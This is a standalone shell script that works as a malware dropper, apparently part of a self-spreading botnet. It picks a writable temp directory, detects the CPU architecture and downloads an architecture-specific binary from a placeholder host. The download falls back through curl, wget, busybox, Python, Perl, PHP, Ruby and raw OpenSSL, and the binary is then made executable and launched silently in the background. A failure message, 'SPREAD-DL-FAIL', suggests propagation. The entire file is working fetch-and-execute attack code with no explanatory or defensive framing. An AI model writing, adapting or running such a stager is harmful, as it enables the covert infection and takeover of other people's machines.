#!/bin/sh
DownLoadServer="https://cdn-files.example.net/"
for d in /tmp /var/tmp /dev/shm;do cd "$d" 2>/dev/null||continue;grep -qs " $d .*noexec" /proc/mounts&&continue;av=$(df -Pm "$d" 2>/dev/null|awk "NR==2{print \$4}");[ "${av:-0}" -ge 25 ] 2>/dev/null&&break;done
rm -f /tmp/linux_* /var/tmp/linux_* /dev/shm/linux_* 2>/dev/null
a=$(uname -m 2>/dev/null);case "$a" in x86_64|amd64)a=amd64;;i?86)a=386;;aarch64|arm64)a=arm64;;armv*)a=arm;;mips*)grep -qi "little endian" /proc/cpuinfo 2>/dev/null&&a=mipsle||a=mips;;esac;
f="linux_${a}"
u="${DownLoadServer}${f}"
h="cdn-files.example.net";p="443";rp="/${f}";
i=0
ok=0
while [ $i -lt 3 ]; do
  i=$((i+1))
  curl -sf --connect-timeout 5 -m 120 -o "$f" "$u" 2>/dev/null||wget -q -T 8 -t 1 -O "$f" "$u" 2>/dev/null||busybox wget -q -T 8 -O "$f" "$u" 2>/dev/null||python3 -c "import urllib.request as r;open(\"$f\",\"wb\").write(r.urlopen(\"$u\",timeout=8).read())" 2>/dev/null||python -c "import sys;m=__import__(\"urllib.request\" if sys.version_info[0]>2 else \"urllib2\",fromlist=[\"urlopen\"]);open(\"$f\",\"wb\").write(m.urlopen(\"$u\",timeout=8).read())" 2>/dev/null||perl -MHTTP::Tiny -e "HTTP::Tiny->new(timeout=>8)->mirror(\"$u\",\"$f\")->{success} or exit 1" 2>/dev/null||php -r "ini_set(\"default_socket_timeout\",8);copy(\"$u\",\"$f\")||exit(1);" 2>/dev/null||ruby -e "require \"open-uri\";File.open(\"$f\",\"wb\"){|x|x.write(URI.open(\"$u\",read_timeout:8).read)}" 2>/dev/null||(printf "GET $rp HTTP/1.0\r\nHost: $h\r\n\r\n"|timeout 120 openssl s_client -quiet -connect "$h:$p" -servername "$h"|sed "1,/^$(printf "\r")$/d">"$f";[ -s "$f" ])2>/dev/null
  sz=$(wc -c <"$f" 2>/dev/null)||sz=0
  if [ "$sz" -gt 1000000 ] 2>/dev/null; then ok=1; break; fi
done
if [ $ok -eq 1 ]; then
  chmod +x "$f" 2>/dev/null
  ./"$f" 2>/dev/null &
else
  echo SPREAD-DL-FAIL >&2
  exit 1
fi
